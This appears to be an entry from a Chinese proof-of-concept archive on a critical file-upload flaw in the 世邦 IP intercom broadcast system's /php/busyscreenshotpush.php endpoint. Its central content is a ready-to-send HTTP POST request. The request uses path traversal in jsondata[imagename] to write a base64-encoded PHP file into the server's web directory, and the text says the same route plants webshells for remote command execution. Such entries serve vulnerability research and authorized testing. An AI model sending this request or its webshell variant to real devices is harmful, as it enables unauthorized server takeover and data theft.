---
title: 世邦IP网络对讲广播系统 /php/busyscreenshotpush.php 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 世邦IP网络对讲广播系统
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/k8MQW93yZO5Jix9sEx7g1DTyC3WOiYspufO_L_FAutWmuE2hYFi8s5nD1lzFm43HNGSkbDqL5YPM6rpa6Uy4AZyZnxP-NMCRyYIRNktPTP1RuJSz0l0yygpeaqr-GkbKbpI_5zFmsaRTsw
references:
- https://cn-sec.com/archives/3041047.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://zhuanlan.zhihu.com/p/690554365
- https://cn-sec.com/archives/2878666.html
- https://rivers.chaitin.cn/blog/cqpfshh0lnec5jjugbfg
- https://github.com/bmth666/bmth_notes/blob/main/AI%E5%8D%8A%E8%87%AA%E5%8A%A8%E5%8C%96%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E6%9F%90IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9F%EF%BC%88%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91%EF%BC%89.md
---

# 世邦IP网络对讲广播系统 /php/busyscreenshotpush.php 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k8MQW93yZO5Jix9sEx7g1DTyC3WOiYspufO_L_FAutWmuE2hYFi8s5nD1lzFm43HNGSkbDqL5YPM6rpa6Uy4AZyZnxP-NMCRyYIRNktPTP1RuJSz0l0yygpeaqr-GkbKbpI_5zFmsaRTsw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：世邦IP网络对讲广播系统
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

该漏洞为“世邦IP网络对讲广播系统 /php/busyscreenshotpush.php 文件上传漏洞”。由于接口未对上传文件类型、路径等参数作有效校验，攻击者可构造如下请求，通过jsondata[imagename]参数路径穿越上传任意文件（如Webshell）到服务器任意目录，配合jsondata[imagecontent]参数将恶意内容写入，最终实现远程命令执行、控制服务器、数据泄露等危害。本漏洞的回显与利用流程中，服务端未对输入做充分过滤，导致任意文件上传成为可能。

## PoC

```http
POST /php/busyscreenshotpush.php HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 183
Content-Type: application/x-www-form-urlencoded
Cookie: 
Accept-Encoding: gzip

jsondata[caller]=1&jsondata[callee]=1&jsondata[imagename]=..\..\..\Wnmp\WWW\upload\1_0_xpatqtml.php&jsondata[imagecontent]=PD9waHAgZWNobyAib3Nqc2ZreG8iOyB1bmxpbmsoX19GSUxFX18pOyA/Pg==
```

独立文件：[`pocs/2026/2026_世邦ip网络对讲广播系统-php-busyscreenshotpush-php-文件上传漏洞.http`](../../pocs/2026/2026_世邦ip网络对讲广播系统-php-busyscreenshotpush-php-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/3041047.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://zhuanlan.zhihu.com/p/690554365
- https://cn-sec.com/archives/2878666.html
- https://rivers.chaitin.cn/blog/cqpfshh0lnec5jjugbfg
- https://github.com/bmth666/bmth_notes/blob/main/AI%E5%8D%8A%E8%87%AA%E5%8A%A8%E5%8C%96%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E6%9F%90IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9F%EF%BC%88%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91%EF%BC%89.md
